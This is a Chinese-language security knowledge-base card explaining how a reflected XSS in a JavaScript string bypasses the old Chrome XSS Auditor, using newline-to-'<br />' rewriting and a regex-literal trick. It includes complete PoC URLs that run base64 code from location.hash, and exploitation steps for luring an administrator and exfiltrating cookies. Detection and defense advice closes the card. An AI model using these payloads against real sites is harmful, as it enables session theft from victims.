---
id: web-generic-xss-chrome-xss-auditor-br-regex-script-breakout-bypass
title: 旧版 Chrome XSS Auditor 绕过：JS 字符串内 </script><script> 闭合重启脚本块，换行被服务端替换为 <br /> 既造成响应与 URL 失配，又让 /<br / 成为正则字面量使 eval(atob(location.hash)) 照常执行
type: scenario
domain: web
path: web/generic/xss
technique: xss-auditor-br-newline-regex-script-breakout
tags:
- xss
- xss-auditor
- chrome
- filter-bypass
- script-context
- regex-literal
- legacy-browser
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1512
  verified_at: '2026-12-22T07:09:10+08:00'
  notes: 已对照原文核对：反射点引号转义但不转义 <>、换行被替换为 <br /> 的 fuzz 结论与原文一致，最终 payload 与 hash 承载 base64 的 eval(atob(location.hash.substr(1))) 及备选 svg 形式 POC 均与原文一致；/<br / 正则字面量与 Auditor 失配解释系按原文 payload 整理；原图（第三方社交平台截图）未本地化，未在旧版 Chrome 复跑。
url: /docs/web/generic/xss/web-generic-xss-chrome-xss-auditor-br-regex-script-breakout-bypass/
draft: false
kb_aliases:
- Chrome XSS Auditor 绕过
- 换行 br 绕过 XSS 过滤器
- </script> 闭合脚本块
- 正则字面量绕过 XSS Auditor
- eval atob location.hash
- 旧版 Chrome XSS 过滤绕过
---

## 一句话结论

当页面把 `error` 参数写进 `<script>` 内的单引号 JS 字符串（引号做了转义，但 `<`、`>` 未转义，换行被替换成 `<br />`）且目标是开着 XSS Auditor 的旧版 Chrome 时：用 `</script>` 直接结束原脚本块、`<script>` 开启新脚本块；新脚本写成 `1<(br=1)*/%0deval(atob(location.hash.substr(1)))`——`%0d`（换行）会被服务端换成 `<br />`，响应里因此多出 URL 中不存在的 `<br />`，让 Auditor 的“响应与 URL 反射一致”比对失配而放行；同时 `<br />` 中的 `/` 恰好闭合 `/<br /` 正则字面量，使后面的 `eval(atob(location.hash.substr(1)))` 成为合法 JS 被执行，真正代码放在 URL `#` 后的 base64 里。

## 原理

- **上下文与 `</script>` 闭合**：反射点在 `<script>` 块的 JS 字符串内（如 `var error = 'aaa\'xxx';`）。HTML 解析器在 script raw text 状态下遇到 `</script>` 就结束脚本元素，与 JS 引号是否闭合无关；因此即使服务端把 `'` 转义成 `\'`，只要未转义 `<`、`>`，`</script><script>...</script>` 就能跳出字符串、另起一个脚本块执行。
- **XSS Auditor 的比对模型**：旧版 Chrome（约 Chrome 4–78）的 XSS Auditor 会把响应中疑似反射的危险 token 与请求 URL 原文比对，二者一致则判为反射型 XSS 并拒绝执行脚本；只要服务端对响应内容做了任何改写、使响应文本与 URL 不再逐字一致，比对就会失配。本例服务端把换行替换为 `<br />`：请求 URL 里是 `%0d`，响应里变成 `<br />`，响应脚本内容在 URL 中找不到完全一致的原文 → Auditor 不拦。
- **`<br />` 为什么没有把 payload 弄坏**：payload `1<(br=1)*/%0deval(...)` 中，`*` 后面紧跟 `/`；JS 在运算符后期望表达式，`/` 被当作正则字面量开头，本会一路读到行尾报“未闭合正则”。换行被替换成 `<br />` 后文本变为 `1<(br=1)*/<br />eval(...)`：`/<br /` 是一个完整正则字面量，其后的 `>` 作为比较运算符连接 `eval(...)`——`(br=1)` 在非严格脚本里隐式创建全局 `br` 并得 1，`1 * 正则` 为 NaN，`1 < NaN` 为 false，但右侧的 `eval(...)` 已在表达式求值中执行。
- **为什么要 `eval(atob(location.hash.substr(1)))`**：真正要执行的 JS 以 base64 编码放在 URL 的 `#` 后（fragment 不会发送到服务端、也不出现在 URL 查询串中，页面 JS 可用 `location.hash` 读取），这样查询参数里的 payload 短且固定，任意长的代码都能从 `#` 带入。页面原有代码中若还有未闭合的 `}`，需要在 payload 前补 `{`（见变体）。
- **替代公开 POC**：`?error=</script><svg><script>{alert(1)%2b%26apos%3B`（`%2b` 为 `+`、`%26apos%3B` 为 `&apos;`）；原文说该 POC 因页面后续要闭合 `}` 所以在前面加了 `{`。
- **边界**：Chrome 78 起移除 XSS Auditor，现代浏览器不属于此场景；若服务端把 `<`/`>` 也转义或对换行不做改写（或替换为去掉换行的形式），此链不成立；只用安全字符时该 payload 依赖 JS 非严格模式（`<script>` 默认）。

## 触发条件

- 反射点在 `<script>` 标签内的 JS 字符串（单/双引号）中；
- 服务端转义了引号，但未转义 `<`、`>`，允许 `</script>` 闭合脚本块；
- 服务端会把换行（`%0d`/`%0a`）替换为 `<br />` 一类带 `/` 的 HTML 片段（`nl2br` 或字符串替换）；
- 浏览器为启用 XSS Auditor 的旧版 Chrome/Chromium（或响应头 `X-XSS-Protection: 1`），默认即会拦截普通反射型 payload；
- 攻击者能把 base64 后的 JS 放进 `location.hash` 并诱导受害者在同页打开该 URL（或页面本身从 hash 取值）。

## 利用步骤

1. 提交含特殊字符的 `error`，观察响应：引号被转义（`\'`）、`<`/`>` 原样、换行变成 `<br />`；定位反射点在 `<script>` 内的 JS 字符串中。
2. 先用 `</script><script>alert(1)</script>` 类 payload 观察 XSS Auditor 拦截（控制台出现 refused to execute a script 提示）。
3. 构造绕过 payload：`</script><script>1<(br=1)*/%0deval(atob(location.hash.substr(1)))</script>`，其中 `%0d` 为换行（经服务端变成 `<br />`）。
4. 把真正要执行的 JS 做 base64 放在 `#` 后，组成最终 URL：`http://<target>/?error=...payload...#<base64-js>`。
5. 诱导管理员/受害者访问该 URL（原文是把 URL 提交到前台可提交 URL 的位置，等管理员点击）；脚本执行后用 `a.click()` 导航等方式把 `document.referrer`/`document.cookie` 外带到攻击者站点（CSP 只允许 `unsafe-inline`、不能加载外部资源时，导航不受 CSP 限制，见关联卡）。
6. 若仍被拦，改用 `<svg><script>{alert(1)%2b%26apos%3B` 等备选 POC，按页面上下文补齐 `{`。

## PoC

原文最终构造的 payload（`email错误` 为页面正常错误文案前缀，`%0d` 为换行，`#xxxxxx` 处放 base64 编码的 JS）：

```text
http://<target>/?error=email错误</script><script>1<(br=1)*/%0deval(atob(location.hash.substr(1)))</script>#<base64-js>
```

示例：要执行 `alert(document.domain)` 时 `#<base64-js>` = `#YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ==`。

服务端（换行→`<br />`）处理后，新脚本块实际变成：

```javascript
1<(br=1)*/<br />eval(atob(location.hash.substr(1)))
```

原文提到的另一公开 POC：

```text
?error=</script><svg><script>{alert(1)%2b%26apos%3B
```

## 变体与关联

- 变体（其它“响应≠URL”改写）：任何使响应 token 与 URL 原文不一致的服务端变换都可取代换行→`<br />`，如 HTML 实体编码、引号替换、大小写变化等，见 [[web-generic-xss-chrome-xss-auditor-reflection-mismatch-bypass]]；另一种 `script` 关键字被替换为空时用大小写 + `docuscriptment` 还原的绕过见 [[web-generic-xss-auditor-script-strip-identifier-rebuild-bypass]]。
- 变体（`<svg><script>` 形式）：`</script><svg><script>{alert(1)%2b%26apos%3B`，利用 SVG 内脚本与 `&apos;` 实体组合；按页面后续代码补 `{`。
- 变体（代码载体）：`eval(atob(location.hash.substr(1)))` 可换成 `eval(name)`（window.name）、`eval(atob(location.search...))` 等；hash 不进服务端日志。
- 关联 [[web-generic-xss-csp-navigation-location-meta-refresh-exfil]]：本文后续利用中 CSP 只允许 `unsafe-inline`、外部资源被 `default-src` 白名单挡住，攻击者用 `a` 标签点击导航把 `document.referrer + document.cookie` 拼进攻击者 URL 外带（导航不受 CSP 资源指令限制；`a.click()` 是 location 跳转的具体写法）。
- 边界：Chrome 78+ 已无 XSS Auditor；现代浏览器只需修复反射点本身。若 `<`/`>` 被转义或换行不改写，本卡 payload 失效。

## 检测与防御

- **修复反射点**：输出到 JS 字符串的变量统一用 `json_encode($v)`/JSON 序列化（同时转义 `<`、`>`、`&` 等）；不要只在引号前后加 `\`。
- **不要依赖 XSS Auditor**：`X-XSS-Protection` 已被现代浏览器废弃，不能在服务端过滤之外当作防线；服务端应对 `<`、`>` 做 HTML 实体编码，避免出现可闭合脚本块的原文。
- **CSP**：使用 nonce/hash 且禁止 `unsafe-inline`；对含敏感 Cookie 的页面限制导航（`sandbox` 不含 `allow-top-navigation`）并加 HttpOnly。
- **检测/审计**：URL 中出现 `</script>`、`<br=1`、`%0d`、`eval(atob(location.hash`、`%2b%26apos%3B` 等特征；反射输出中引号已转义但 `<`/`>` 未转义即为风险信号；WAF 不可能长期依赖 Auditor 行为，应以输出编码为准。
